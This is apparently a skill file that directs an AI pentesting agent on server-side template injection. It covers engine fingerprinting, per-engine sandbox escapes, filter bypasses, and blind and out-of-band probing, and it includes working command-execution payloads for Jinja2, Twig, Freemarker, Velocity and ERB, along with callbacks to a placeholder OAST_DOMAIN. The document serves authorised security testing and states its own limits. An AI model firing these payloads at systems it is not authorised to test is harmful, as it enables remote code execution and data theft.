---
name: web-ssti
description: "Invoke this skill when user input reaches a server-side template engine: engine fingerprinting with polyglot probes, sandbox and filter escape per engine family, blind and OOB delivery, and proving code or file access from a rendered template."
phase: [vuln, exploit]
keywords: [ssti, template injection, jinja, freemarker, velocity]

---

# Server-Side Template Injection

The signal is arithmetic: `{{7*7}}` rendering as `49` means the input is evaluated, not escaped. From there the question is which engine, what sandbox, and how far the object graph reaches.

Attribution: condensed and rewritten from `SnailSploit/Claude-Red` `Skills/web/offensive-ssti` (MIT).

## Boundaries

- Fingerprint with arithmetic first; do not start with an RCE payload.
- Command execution payloads run `id` or a marker write; no reverse shell against production.
- Blind payloads use OAST_DOMAIN; never rely on response reflection alone when the render is asynchronous.

## Checklist

### 1. Identify the injection point

- Reflected name fields, email templates, invoice headers, notification subjects, PDF generators, error pages that echo input.
- Inputs that are rendered twice: form value in HTML and again in a mail body.
- Client-side template engines (Angular, Vue) look similar but execute in the browser — check whether the payload runs server-side by using `7*7` and inspecting the rendered HTML source.

### 2. Fingerprint the engine

- `{{7*7}}` → 49 suggests Jinja2, Twig, Nunjucks or Handlebars (Handlebars leaves it literal).
- `${7*7}` → 49 suggests Freemarker, Velocity, JSP EL, Thymeleaf (EL), or Spring.
- `#{7*7}` suggests Ruby ERB or a Java EL variant.
- `<%= 7*7 %>` suggests ERB or EJS.
- Distinguish Jinja2 from Twig with `{{7*'7'}}`: Jinja2 gives `7777777`, Twig gives `49`.
- Freemarker versus Velocity: `${7*7}` works in both; test `<#assign x=7>${x}` (Freemarker) and `#set($x=7)${x}` (Velocity).

### 3. Escape per engine

- Jinja2: reach `config`, `self.__init__.__globals__`, then `os.popen`; look for `lipsum`, `cycler`, `joiner` when globals are filtered.
- Twig: `_self.env.registerUndefinedFilterCallback`, `filter`, `map`, `sort` with a callable; PHP object chains via `_self`.
- Freemarker: `?new()` with `Execute`/`freemarker.template.utility.Execute`, or `ObjectConstructor` when the class resolver allows it.
- Velocity: `$class.inspect('java.lang.Runtime')` and reflection chains.
- ERB/EJS: direct Ruby/JS evaluation; check whether the template is evaluated with a restricted binding.
- Thymeleaf: `__${...}__` preprocessing, `T(java.lang.Runtime)` when Spring EL is active.

### 4. Deal with filters

- Bracket and attribute access instead of dots: `{{''['__class__']}}`.
- String concatenation to rebuild keywords: `{{'__cla'+'ss__'}}`.
- Hex/unicode escapes, `attr` filter in Jinja2, `|map|join` in Twig.
- Length limits: build the payload in several parameters if the field truncates.

### 5. Blind and chained

- Time-based: Jinja2 `{{ ''.__class__.__mro__[1].__subclasses__() }}` variants that sleep; Freemarker `?api` timing.
- OOB: force an HTTP request from the template to OAST_DOMAIN.
- Chain: SSTI in a PDF generator often means file read of the generated document and adjacent templates.

## Reference

| Engine | Probe | Reach |
|---|---|---|
| Jinja2 | `{{7*'7'}}` → 7777777 | `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` |
| Twig | `{{7*'7'}}` → 49 | `{{_self.env.registerUndefinedFilterCallback("exec")}}` |
| Freemarker | `${7*7}` | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| Velocity | `#set($x=7)${x}` | `$class.inspect("java.lang.Runtime")` |
| ERB | `<%= 7*7 %>` | `<%= system("id") %>` |

## Evidence gate

- The arithmetic probe output plus the engine identified.
- The executed command output or the file content read, with the exact request.
- For blind: the timing delta or OAST record.

## Stop conditions

- Arithmetic evaluates but every object path is sandboxed and no OOB channel exists: record "template evaluation confirmed, no escape" with the payloads tried.
- The reflection is client-side only: hand off to web-xss.
